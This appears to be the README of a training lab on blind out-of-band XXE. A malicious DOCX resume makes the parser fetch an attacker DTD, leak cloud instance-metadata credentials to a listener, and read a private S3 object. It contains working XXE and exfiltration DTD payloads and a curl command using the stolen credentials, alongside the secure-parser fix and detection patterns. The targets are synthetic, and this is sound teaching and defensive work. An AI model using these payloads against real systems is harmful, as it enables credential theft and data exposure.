# Lab 09: Blind OOB XXE (DOCX Resume → IMDS → S3)

- **Vulnerability Category**: XML External Entity (XXE) injection via DOCX, blind out-of-band
- **Difficulty**: Advanced
- **Tech Stack**: Python 3.12 + Flask + lxml + defusedxml + Gunicorn, mock IMDS, mock S3, OOB canary
- **Roadmap Category**: 12 — XXE Injection
- **Docker Profile**: `xxe-02`
- **Flag**: `FLAG{xxe_d0cx_1md5_cr3ds}`

---

## Scenario Overview

**HireFlow** is a resume-screening product used by the **Northstar Talent**
workspace. Recruiters upload DOCX resumes, a background worker extracts the
text in memory, and the pipeline shows keyword matches and a rubric score. The
resume text itself is never displayed, returned by the API, or written to the
candidate record.

The importer has a legacy compatibility feature: older resumes can carry
legacy XML declarations and remote style definitions, and HireFlow loads those
definitions while reading the file. The XML parser is configured to resolve
entities and load external DTDs.

The screening worker runs on a cloud instance with an attached IAM role. A
private S3 bucket holds offer letters and compensation data:

```text
s3://hireflow-resumes/private/offer-letters/2026/flag.txt
```

You are signed in as **Maya Chen** (`maya.chen@hireflow.io`), a talent
operations lead. Upload a resume that makes HireFlow's parser fetch an
attacker-controlled DTD, read the instance metadata service, leak the role's
temporary AWS credentials, and use them to retrieve the private object.

The product response never reflects the parsed document. The only proof of
the exploit is the traffic arriving at your out-of-band listener.

---

## Learning Objectives

By completing this lab you will be able to:

1. Treat DOCX as an XML document inside a ZIP package, not as an opaque file.
2. Explain the difference between in-band and blind XXE.
3. Use an external DTD and parameter entities to exfiltrate data over HTTP
   when the application does not reflect the parsed value.
4. Recognize SSRF-style access to `169.254.169.254` as a credential-theft
   primitive when it is reachable from the parser.
5. Chain a document-parsing bug to cloud credential exposure and private object
   access.
6. Fix the parser without breaking normal DOCX screening.
7. Distinguish an attacker-owned OOB listener from a third-party canary-token
   service.

---

## Lab Architecture

```text
Browser
  |
  |  POST /api/candidates   (multipart DOCX)
  v
HireFlow app  :8081
  |  validate ZIP + queue
  |  background screening worker
  |  lxml XMLParser(resolve_entities=True, load_dtd=True)
  |
  |  1. fetch external DTD
  |  2. DTD defines a parameter entity that reads a target URL
  |  3. DTD rewrites it into a leak URL and fetches it
  v
OOB canary  :8082
  |- serves /dtd/<token>
  |- records the target-read and the leaked value
  ^
  |  target URL chosen by the attacker
  |
Mock IMDS  169.254.169.254  (internal Docker network only)
  |- /latest/meta-data/iam/security-credentials/
  |- /latest/meta-data/iam/security-credentials/resume-renderer-role
  |- returns synthetic temporary credentials
  |
  v
Mock private S3  :8083
  |- validates the stolen access key + session token
  |- returns the lab flag
```

All four services are synthetic. The IMDS and S3 services use lab-only
credentials, and no request ever reaches a real AWS endpoint.

### Seeded accounts

| Email | Password | Role |
|---|---|---|
| `maya.chen@hireflow.io` | `attacker123` | Talent Operations Lead |
| `devon.ross@hireflow.io` | `P@sswordVictim2026!` | Head of Talent |

---

## The Product Flow

```text
Browser
  |  POST /api/candidates   (role + resume)
  v
Flask intake
  |- size limit, ZIP path checks, macro checks, external-relationship checks
  |- secure mode: parse every XML part once with defusedxml
  v
202 Accepted
  { "ok": true, "candidate": { "id": "c-…", "status": "queued" } }
  v
Background worker
  |- read word/document.xml (and other DOCX XML parts)
  |- parse XML
  |- count rubric keywords
  |- discard the text
  v
Candidate page
  |- status: indexed / failed
  |- rubric match percentage
  |- keyword labels and counts only
```

The page shows only screening metadata. There is no "extracted text" panel and
no API field containing the document body. That is what makes the lab blind.

The **Settings → Document processing** page shows the current parser
configuration. In vulnerable mode the compatibility layer is enabled; in secure
mode it is blocked. This is a product-level explanation of the mode switch, not
a debug panel.

---

## The Root Cause (Developer Mindset)

The vulnerable branch in `app/server.py` uses lxml with DTD loading and entity
resolution enabled:

```python
parser = etree.XMLParser(
    resolve_entities=True,
    no_network=False,
    load_dtd=True,
    huge_tree=False,
    recover=False,
)
parser.resolvers.add(RemoteEntityResolver())
root = etree.fromstring(data, parser=parser)
```

`RemoteEntityResolver` is a small compatibility shim. It accepts any HTTP or
HTTPS URL and fetches it with `urllib`:

```python
def resolve(self, url, pubid, context):
    if not url.lower().startswith(("http://", "https://")):
        return None
    request = Request(url, headers={"User-Agent": config.REMOTE_ENTITY_USER_AGENT})
    with build_opener(ProxyHandler({})).open(request, timeout=5) as response:
        body = response.read(MAX_ENTITY_BYTES + 1)
    return self.resolve_string(body, context)
```

This stand-in exists because the lab image may be built against a libxml2
without HTTP support. It is also a realistic finding: applications often add
their own resolvers to support remote templates or imports, and those resolvers
can bypass parser-level restrictions.

The underlying bugs are independent of the resolver:

- **DTDs are allowed** on untrusted input.
- **Entities are resolved** on untrusted input.
- **Network access is enabled**, so `http(s)://` entities work.
- The application **fetches remote resources** on behalf of the document.

### Why the exploit must be blind

An in-band XXE reflects the entity value back in the response. Here, the
screening response contains only `id`, `status`, `match`, and keyword counts.
The parsed text is discarded.

To exfiltrate data anyway, the attacker uses an **external DTD**:

1. The DOCX references an attacker-controlled DTD.
2. The DTD defines a parameter entity that reads a target URL.
3. A second parameter entity embeds that value into another URL.
4. The parser fetches that URL, sending the secret to the listener.

This is the standard technique when the application has no output channel for
the entity. The listener returns a harmless DTD comment so the document still
parses and the product continues normally.

### Why `169.254.169.254` matters

Cloud instances expose an internal metadata service on the link-local address
`169.254.169.254`. On AWS, an attached instance role is reachable at:

```text
/latest/meta-data/iam/security-credentials/
/latest/meta-data/iam/security-credentials/<role>
```

The second endpoint returns JSON containing `AccessKeyId`, `SecretAccessKey`,
and `Token`. If a server-side XML parser can make HTTP requests, the parser can
read the instance's role credentials even though the attacker has no shell.

The mock IMDS in this lab permits IMDSv1 by default, which is the
misconfiguration the lab demonstrates. Real environments should enforce
IMDSv2 and restrict network access to the metadata service.

---

## The Payload

### 1. Clean DOCX

A normal resume exercises the product:

```bash
python payloads/build_xxe_docx.py --out clean.docx
```

Upload it to confirm the importer works and the candidate is indexed.

### 2. General-entity ping (is the parser fetching?)

Create a ping token in the canary console and build:

```bash
python payloads/build_xxe_docx.py \
  --out probe.docx \
  --ping-url http://xxe02-canary:9000/ping/<token>
```

The document contains:

```xml
<!DOCTYPE w:document [
  <!ENTITY canary SYSTEM "http://xxe02-canary:9000/ping/<token>">
]>
<w:document ...>
  <w:body>
    ...
    <w:p><w:r><w:t>&canary;</w:t></w:r></w:p>
  </w:body>
</w:document>
```

If the canary records a `ping` hit, the parser is resolving
attacker-controlled external entities. The product page stays blind.

### 3. External DTD for role discovery

Create a token whose target is:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Build the DOCX:

```bash
python payloads/build_xxe_docx.py \
  --out role-discovery.docx \
  --dtd-url http://xxe02-canary:9000/dtd/<token>
```

The document contains:

```xml
<!DOCTYPE w:document [
  <!ENTITY % dtd SYSTEM "http://xxe02-canary:9000/dtd/<token>">
  %dtd;
]>
```

The canary serves this DTD:

```xml
<!ENTITY % file SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://xxe02-canary:9000/leak/<token>?d=%file;'>">
%eval;
%exfil;
```

What happens:

1. `%dtd;` loads the external DTD.
2. `%file` reads the role list.
3. `%eval` builds a second entity named `exfil` whose URL contains `%file`.
4. `%exfil;` fetches the leak URL, appending the role name as `?d=...`.
5. The canary records the hit and returns an XML comment.

The leaked value is the role name:

```text
resume-renderer-role
```

### 4. External DTD for credential theft

Create a second token whose target is:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/resume-renderer-role
```

Build and upload another DOCX with that token's DTD URL. The canary decodes the
leaked JSON:

```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAQ7XK2M9P4R6T8V0W2",
  "SecretAccessKey": "Hf3kQ9mZ2rT7xW1pL6vN8cB4dY5sJ0aGH7uK2pR9",
  "Token": "IQoJb3JpZ2luX2VjEH8a…",
  "Expiration": "2026-12-15T…"
}
```

### 5. Use the credentials

The mock S3 service validates the access key and session token, then returns the
private object:

```bash
curl -H "x-amz-security-token: $TOKEN" \
  -H "Authorization: AWS4-HMAC-SHA256 Credential=$ACCESS_KEY/20261215/us-east-1/s3/aws4_request, SignedHeaders=host;x-amz-date;x-amz-security-token, Signature=lab" \
  http://127.0.0.1:8083/hireflow-resumes/private/offer-letters/2026/flag.txt
```

The response contains:

```text
FLAG{xxe_d0cx_1md5_cr3ds}
```

The mock bucket does not verify a real SigV4 signature. It proves the impact:
temporary role credentials captured through the parser grant access to private
data.

---

## Why the Canary Returns a DTD Comment

If the leak endpoint returned an empty body or an HTTP error, libxml2 could
abort parsing and the candidate would show as failed. The lab uses:

```http
HTTP/1.1 200 OK
Content-Type: application/xml

<!-- hireflow-canary -->
```

A comment is a valid XML construct in the place where the DTD is expanded, so
the parser finishes, the resume is indexed, and the product looks normal. The
leak has already happened by then.

The canary also records raw query strings without form-style `+` decoding. A
synthetic session token can contain `+`; normal `request.args` parsing would
turn it into a space and corrupt the captured value.

---

## Manual Reproduction

1. Start the lab in vulnerable mode and open `http://127.0.0.1:8081`.
2. Sign in with `maya.chen@hireflow.io` / `attacker123`.
3. Open **Candidates** and upload a clean DOCX. Confirm it reaches **Indexed**
   and shows keyword matches.
4. Open the canary console at `http://127.0.0.1:8082`.
5. Create a token:
   - Label: `IMDS role discovery`
   - Target: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
6. Build `role-discovery.docx` with the token's DTD URL and upload it.
7. Open the token detail page. A `dtd` hit and a `leak` hit appear. The leak
   contains `resume-renderer-role`.
8. Create a second token:
   - Label: `IMDS credentials`
   - Target: `http://169.254.169.254/latest/meta-data/iam/security-credentials/resume-renderer-role`
9. Build `credential-theft.docx` with the second DTD URL and upload it.
10. The token page shows the leaked credential JSON.
11. Use the access key and session token against
    `http://127.0.0.1:8083/hireflow-resumes/private/offer-letters/2026/flag.txt`.

The candidate pages remain blind throughout: status, rubric match, and keyword
counts only. The canary console is the attacker's only view of the leaked data.

### Using the builder

```bash
python payloads/build_xxe_docx.py --help

# clean resume
python payloads/build_xxe_docx.py --out clean.docx

# callback probe
python payloads/build_xxe_docx.py --out probe.docx \
  --ping-url http://xxe02-canary:9000/ping/<token>

# external DTD
python payloads/build_xxe_docx.py --out payload.docx \
  --dtd-url http://xxe02-canary:9000/dtd/<token>
```

The builder writes a normal WordprocessingML package with the DTD placed before
the `w:document` root in `word/document.xml`.

---

## Automated Verification

```bash
python labs/12-xxe-injection/xxe-02-docx-aws-credentials/exploit.py \
  --url http://127.0.0.1:8081 \
  --canary-url http://127.0.0.1:8082 \
  --s3-url http://127.0.0.1:8083 \
  --expected-mode vulnerable
```

The verifier:

1. confirms HireFlow, the canary, and the mock S3 are healthy
2. checks that a wrong password is rejected
3. signs in as Maya and opens the candidate pipeline
4. uploads a clean DOCX and waits for it to be indexed
5. confirms the resume text is absent from the API, the page, and the upload
   response
6. uploads a ping DOCX and observes whether the canary fires
7. in vulnerable mode, leaks the IMDS role name through an external DTD
8. leaks the role's temporary credentials through a second DTD
9. confirms the credentials do not appear anywhere in the product UI
10. verifies anonymous S3 access is denied, the stolen credentials can list the
    bucket and read the flag, and a tampered session token is rejected

Secure mode:

```bash
python labs/12-xxe-injection/xxe-02-docx-aws-credentials/exploit.py \
  --url http://127.0.0.1:8081 \
  --canary-url http://127.0.0.1:8082 \
  --s3-url http://127.0.0.1:8083 \
  --expected-mode secure
```

In secure mode the verifier:

1. confirms the clean DOCX still indexes
2. uploads ping and DTD payloads and expects HTTP `400`
3. confirms no canary callback occurs
4. confirms the private S3 object remains inaccessible without credentials

Through Nginx Basic Auth:

```bash
python labs/12-xxe-injection/xxe-02-docx-aws-credentials/exploit.py \
  --url https://lab.example.com \
  --canary-url http://127.0.0.1:8082 \
  --s3-url http://127.0.0.1:8083 \
  --basic-auth student:password \
  --expected-mode vulnerable
```

`--expected-mode` is optional. Without it, the verifier auto-detects the mode
from the ping behavior and checks it against the `X-Lab-Mode` response header.

---

## Secure Mode (The Fix)

Secure mode keeps the DOCX importer and changes the XML parser:

```python
from defusedxml import DefusedXmlException
from defusedxml import ElementTree as DefusedET

upper = data.upper()
if b"<!DOCTYPE" in upper or b"<!ENTITY" in upper:
    raise UnsafeDocumentError("DTDs and entity declarations are not allowed.")

try:
    root = DefusedET.fromstring(
        data,
        forbid_dtd=True,
        forbid_entities=True,
        forbid_external=True,
    )
except (DefusedXmlException, StdET.ParseError, ValueError) as error:
    raise UnsafeDocumentError("The XML part is not safe to parse.") from error
```

Secure mode also parses **every XML part at intake**:

```python
def validate_docx_secure(path, parts):
    with zipfile.ZipFile(path) as archive:
        for name in parts:
            parse_xml_secure(archive.read(name))
```

If any part contains a DTD or entity, the upload is rejected with a generic
HTTP `400` before it enters the screening queue. Clean DOCX files continue to
index normally.

`forbid_dtd=True` is the security boundary. The explicit string check is
defense-in-depth and gives a clearer product error, but it is not sufficient on
its own: encodings, whitespace, and parser differences can defeat a denylist.

### Defense-in-depth in secure mode

- **8 MB document cap** and an additional request cap.
- **ZIP path validation** rejects absolute paths, `..`, backslashes, and drive
  letters.
- **Compression-ratio checks** limit ZIP bombs.
- **Macro and ActiveX part rejection**.
- **External relationship rejection** at the package level.
- **All XML parts parsed with defusedxml**, not just `word/document.xml`.
- **Random storage names** and deletion after screening.
- **No text reflection** in the product API or UI.
- **Restrictive headers** (`nosniff`, `DENY`, `no-referrer`) and a CSP on HTML
  responses in secure mode.
- **Unprivileged application container**.
- **No host route to the mock IMDS**; the metadata appliance exists only on an
  internal Docker network.

Removing DOCX support would also stop the payload, but it avoids the lesson.
The correct fix is to parse untrusted XML with DTDs and entities disabled.

---

## Vulnerable vs. Secure

| Behavior | Vulnerable | Secure |
|---|---|---|
| Clean DOCX indexing | `202` → indexed | `202` → indexed |
| Resume text reflected | never | never |
| General entity ping | canary hit | no hit |
| External DTD | fetched | rejected at intake |
| IMDS role leak | leaked OOB | no callback |
| IMDS credential leak | leaked OOB | no callback |
| Private S3 object | readable with stolen credentials | stays locked |
| Malicious DOCX response | accepted | generic `400` |
| Wrong password | `401` | `401` |

The verifier checks the ping behavior in both modes before deciding which branch
to run. That prevents a header-only mode spoof from producing a false pass.

---

## Detection and Monitoring

On the server side, the malicious upload looks like an ordinary authenticated
DOCX. Detection points:

- `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, `PUBLIC`, `%dtd;`, or `%exfil;` inside
  `word/document.xml` or other DOCX XML parts.
- A DOCX whose `word/document.xml` references an external DTD.
- Outbound HTTP requests from the document importer, especially to raw IP
  addresses or `169.254.169.254`.
- DNS or HTTP callbacks to unfamiliar domains shortly after an upload.
- IMDS access from an application process that has no legitimate reason to call
  the metadata service.
- S3 `AccessDenied` or unusual `GetObject` calls using an instance role.
- Candidates that finish screening unusually slowly because an external fetch
  timed out.

A WAF rule for `<!DOCTYPE` can help, but it is not a fix. The parser must not
resolve entities on untrusted input, and the network should not allow arbitrary
outbound requests from the screening worker.

---

## Real-World Context

XXE is tracked as **CWE-611: Improper Restriction of XML External Entity
Reference**. The OWASP **XML External Entity Prevention Cheat Sheet** recommends
disabling DTDs, external entities, and external DTD loading for all untrusted
XML.

DOCX is a ZIP package of XML parts, so any importer that parses
`word/document.xml` is an XML parser sink. The same pattern appears in:

- resume and document importers
- SVG and image metadata processors
- SOAP and XML APIs
- feed readers and sitemap importers
- office document preview and conversion services

The 2019 **Capital One** breach is the canonical cloud credential-theft story:
a misconfigured server-side request capability reached the EC2 metadata service
and returned an instance role's temporary credentials. That incident used SSRF,
not XXE, but the second half of the chain is identical: metadata access leads to
role credentials, and role credentials lead to private object storage.

This lab combines both lessons in a single product flow. The metadata service
and bucket are synthetic, and the credentials are lab-only.

### OOB listeners vs. canary tokens

Tools such as Burp Collaborator, `interactsh`, and Canarytokens.org provide
callback infrastructure. Canarytokens.org also offers Office documents that
phone home when opened. Those are **detection** canaries: they tell a defender
that a document was opened.

The canary in this lab is different. It is **attacker infrastructure**:

- it serves a malicious external DTD
- it reads a target URL through the parser
- it captures the leaked value in a query string
- it returns a valid DTD comment so parsing continues

The console is provided so the lab is self-contained. In a real engagement, the
tester would use their own listener and would not expose it publicly.

---

## Project Layout

```text
labs/12-xxe-injection/xxe-02-docx-aws-credentials/
├── README.md
├── exploit.py                     # automated verifier for both modes
├── docker-compose.lab.yml         # standalone four-service stack
├── payloads/
│   ├── build_xxe_docx.py          # clean / ping / external-DTD DOCX builder
│   └── __init__.py
├── app/
│   ├── Dockerfile
│   ├── requirements.txt
│   ├── .dockerignore
│   ├── server.py                  # HireFlow product, parser modes, worker
│   ├── config.py
│   ├── static/
│   │   ├── style.css
│   │   └── app.js
│   ├── templates/
│   │   ├── landing.html
│   │   ├── login.html
│   │   ├── app_base.html
│   │   ├── dashboard.html
│   │   ├── candidates.html
│   │   ├── candidate_detail.html
│   │   ├── roles.html
│   │   ├── interviews.html
│   │   ├── settings.html
│   │   └── partials/
│   │       ├── sidebar.html
│   │       └── topbar.html
│   └── uploads/                   # runtime storage, deleted after screening
├── canary/
│   ├── Dockerfile
│   ├── requirements.txt
│   └── server.py                  # token API, DTD server, leak inbox, console
├── imds/
│   ├── Dockerfile
│   └── server.py                  # synthetic 169.254.169.254
└── s3/
    ├── Dockerfile
    └── server.py                  # synthetic private bucket
```

---

## Running the Lab

### Standalone compose

From this directory:

```bash
# Vulnerable
MODE=vulnerable docker compose -f docker-compose.lab.yml up --build

# Secure
MODE=secure docker compose -f docker-compose.lab.yml up --build
```

Open:

- HireFlow: `http://127.0.0.1:8081`
- Canary console: `http://127.0.0.1:8082`
- Mock S3: `http://127.0.0.1:8083`

### Root orchestrator

Set the mode in the repository root `.env`:

```ini
MODE=vulnerable
PORT=8081
CANARY_PORT=8082
S3_PORT=8083
HOST_BIND_IP=127.0.0.1
```

Then:

```bash
make up LAB=xxe-02
make test LAB=xxe-02
```

For secure mode, change `.env` to `MODE=secure`, rebuild, and run the verifier
with `--expected-mode secure`.

### Rebuilding after a mode change

The mode is passed as an environment variable. Recreate the containers after
editing `.env`:

```bash
docker compose --env-file .env --profile xxe-02 up --build -d
```

or:

```bash
make reset LAB=xxe-02
```

### Public deployment

The HireFlow app can sit behind Nginx Basic Auth. The canary and mock S3 must
stay bound to `127.0.0.1`; reach them through an SSH tunnel:

```bash
ssh -L 8082:127.0.0.1:8082 -L 8083:127.0.0.1:8083 student@lab.example.com
```

A minimal Nginx location:

```nginx
location / {
    auth_basic "Vulnerability Lab";
    auth_basic_user_file /etc/nginx/.htpasswd;
    client_max_body_size 10m;
    proxy_pass http://127.0.0.1:8081;
    proxy_set_header Host $host;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

Do not expose the canary console publicly. It is intentionally unauthenticated
attacker tooling.

---

## Troubleshooting

| Symptom | Likely cause |
|---|---|
| `401` from the verifier | Nginx Basic Auth is enabled; pass `--basic-auth user:password` |
| `Target reports SECURE, but VULNERABLE was expected` | `.env` still has `MODE=secure`; rebuild the containers |
| Clean DOCX does not index | The worker or app container is unhealthy; check `docker compose logs` |
| Probe DOCX accepted but no ping hit | The parser resolver is not fetching HTTP, or the canary is unreachable from the app network |
| DTD hit arrives but no leak | The target URL is wrong, the IMDS service is not on the app's network, or the leaked value broke the DTD |
| IMDS role request returns `401` | `REQUIRE_IMDSV2=true` was set; the lab expects IMDSv1 for the vulnerable path |
| S3 returns `403` with stolen credentials | The access key or session token does not match between the IMDS and S3 containers |
| Port already in use | Another lab is using `8081`, `8082`, or `8083`; only one lab runs at a time |
| `413` through Nginx for a small DOCX | Nginx `client_max_body_size` is below the request cap; set it to at least `10m` |
| Canary console shows raw JSON but the UI is blank | This is expected; the product is blind and never displays the leak |

The `X-Lab-Mode` header is a lab testing aid. A real production application
would not advertise its security mode.

---

## Ethics

Run these tests only against systems you own or have explicit authorization to
test. Start with harmless callbacks before reading sensitive files, avoid real
customer data, and report findings responsibly. This lab is self-contained; the
only intended targets are the synthetic IMDS, the synthetic S3 bucket, and the
lab-owned canary.
